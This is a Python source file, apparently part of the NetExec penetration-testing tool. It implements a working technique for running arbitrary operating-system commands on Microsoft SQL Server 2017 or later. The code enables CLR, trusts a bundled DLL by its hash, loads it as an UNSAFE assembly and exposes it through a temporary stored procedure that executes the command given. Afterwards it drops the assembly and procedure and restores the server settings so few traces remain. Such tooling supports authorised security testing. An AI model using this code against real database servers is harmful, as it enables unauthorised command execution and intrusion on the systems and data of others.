from os import path
from pathlib import Path
from nxc.paths import DATA_PATH
from nxc.helpers.misc import gen_random_string


class CLREXEC:
    def __init__(self, mssql):
        self.mssql = mssql
        self.mssql_conn = mssql.conn
        self.logger = mssql.logger
        self.assembly_name = f"nxc_mssql_{gen_random_string(10)}"
        self.procedure_name = f"nxc_mssql_{gen_random_string(10)}"
        self.assembly_hex = None
        self.classname = "StoredProcedures"
        self.method = "ExecuteCommand"
        self.clr_assembly = path.join(DATA_PATH, "mssql_clr", "default_cmd_assembly.dll")

    def execute(self, command, get_output):
        """Returns the command output on success, or None if the assembly never ran (pre-flight failure)."""
        escaped_command = command.replace("'", "''") if command else ""
        output = ""

        if not Path(self.clr_assembly).is_file():
            self.logger.fail(f"CLR assembly not found: {self.clr_assembly}")
            return None

        # sp_add_trusted_assembly does not exist before SQL Server 2017 (14.x)
        if int(self.mssql.version.split(".")[0]) < 14:
            self.logger.fail("clrexec requires SQL Server 2017 or later")
            return None

        with open(self.clr_assembly, "rb") as f:
            data = f.read()
        self.assembly_hex = f"0x{data.hex()}"

        self.mssql.backup_and_enable("advanced options")
        self.mssql.backup_and_enable("clr enabled")

        trust_query = f"""
        DECLARE @hash VARBINARY(64);
        SELECT @hash = HASHBYTES('SHA2_512', {self.assembly_hex});
        EXEC sp_add_trusted_assembly @hash = @hash, @description = N'{self.assembly_name}';
        """
        self.logger.debug(f"Trusting the assembly: {trust_query}")
        self.mssql_conn.sql_query(trust_query)
        if self.mssql_conn.lastError:
            self.logger.fail(f"Error trusting assembly: {self.mssql_conn.lastError}")
            self.cleanup()
            self.restore_all()
            return None

        # This try/except is mandatory because we have to make sure what we added is deleted
        # And I have had strange time out once, hence the need
        try:
            create_assembly_query = f"""
            CREATE ASSEMBLY [{self.assembly_name}]
                FROM {self.assembly_hex}
                WITH PERMISSION_SET = UNSAFE;
            """
            self.logger.debug(f"Creating assembly: {create_assembly_query}")
            self.mssql_conn.sql_query(create_assembly_query)
            if self.mssql_conn.lastError:
                self.logger.fail(f"Error creating assembly: {self.mssql_conn.lastError}")
                return None

            create_proc_query = f"""
            CREATE PROCEDURE [{self.procedure_name}] @cmd NVARCHAR(MAX)
                AS EXTERNAL NAME [{self.assembly_name}].[{self.classname}].[{self.method}];
            """
            self.logger.debug(f"Creating procedure: {create_proc_query}")
            self.mssql_conn.sql_query(create_proc_query)
            if self.mssql_conn.lastError:
                self.logger.fail(f"Error creating procedure: {self.mssql_conn.lastError}")
                return None

            exec_query = f"EXEC [{self.procedure_name}] @cmd = N'{escaped_command}';"
            self.logger.debug(f"Executing: {exec_query}")
            raw = self.mssql_conn.sql_query(exec_query)
            if self.mssql_conn.lastError:
                self.logger.fail(f"Error executing procedure: {self.mssql_conn.lastError}")
                return None

            if get_output:
                self.logger.debug(f"Raw results: {raw}")
                if raw and raw[0]:
                    first_val = next(iter(raw[0].values()))
                    if isinstance(first_val, bytes):
                        output = first_val.decode("cp850").strip()
                    elif first_val is not None:
                        output = str(first_val).strip()
        except Exception as e:
            self.logger.fail(f"Error during clrexec execution: {e}")
        finally:
            self.cleanup()
            self.restore_all()
        return output

    def cleanup(self):
        if not self.assembly_hex:
            return

        untrust_query = f"""
        DECLARE @hash VARBINARY(64);
        SELECT @hash = HASHBYTES('SHA2_512', {self.assembly_hex});
        EXEC sp_drop_trusted_assembly @hash = @hash;
        """
        self.logger.debug(f"Untrusting the assembly: {untrust_query}")
        self.mssql_conn.sql_query(untrust_query)
        if self.mssql_conn.lastError:
            self.logger.error(f"Untrusting the assembly failed, artifacts may remain: {self.mssql_conn.lastError}")

        cleanup_query = f"""
        IF OBJECT_ID('{self.procedure_name}') IS NOT NULL
            DROP PROCEDURE [{self.procedure_name}];
        IF EXISTS (SELECT 1 FROM sys.assemblies WHERE name = '{self.assembly_name}')
            DROP ASSEMBLY [{self.assembly_name}];
        """
        self.logger.debug(f"Removing the assembly and the procedure: {cleanup_query}")
        self.mssql_conn.sql_query(cleanup_query)
        if self.mssql_conn.lastError:
            self.logger.error(f"Removing the assembly and the procedure failed, artifacts may remain: {self.mssql_conn.lastError}")

    def restore_all(self):
        self.mssql.restore("clr enabled")
        self.mssql.restore("advanced options")
